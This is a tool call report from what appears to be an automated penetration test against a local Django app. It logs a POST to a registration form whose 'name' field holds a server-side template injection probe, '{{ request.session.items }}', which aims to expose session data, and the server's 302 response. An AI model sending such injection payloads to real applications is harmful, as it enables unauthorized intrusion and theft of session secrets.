# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: post_step1_session_items_ssti
- **Call ID**: 3IfLNpNZsHWJngul8HWeZe6XM9c

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=574YWxUlGuksNkJMqcVbLaocNtyDppHt
    Referer: http://127.0.0.1:32795/accounts/register/step1/
https: auto
method: POST
post-params: csrfmiddlewaretoken=yAYPIsHklA93O23EWyDUmQFB49IMdi1etxSDuPrvRUjlrcCgcAoVXQTDHs6fsxyx&name={{ request.session.items }}&password=SstiTest123!
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (524 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=574YWxUlGuksNkJMqcVbLaocNtyDppHt
Referer: http://127.0.0.1:32795/accounts/register/step1/
Content-Length: 149

csrfmiddlewaretoken=yAYPIsHklA93O23EWyDUmQFB49IMdi1etxSDuPrvRUjlrcCgcAoVXQTDHs6fsxyx&name=%7B%7B+request.session.items+%7D%7D&password=SstiTest123%21
[info] remote 127.0.0.1:32795 is open
[info] dns: 712ns, connect: 418.746µs, server: 14.508785ms, total: 15.957953ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-76388288.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 04:30:38 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=910r4ta8mpftvlobfw537yfz4n7n98mp; expires=Thu, 03 Dec 2026 04:30:38 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
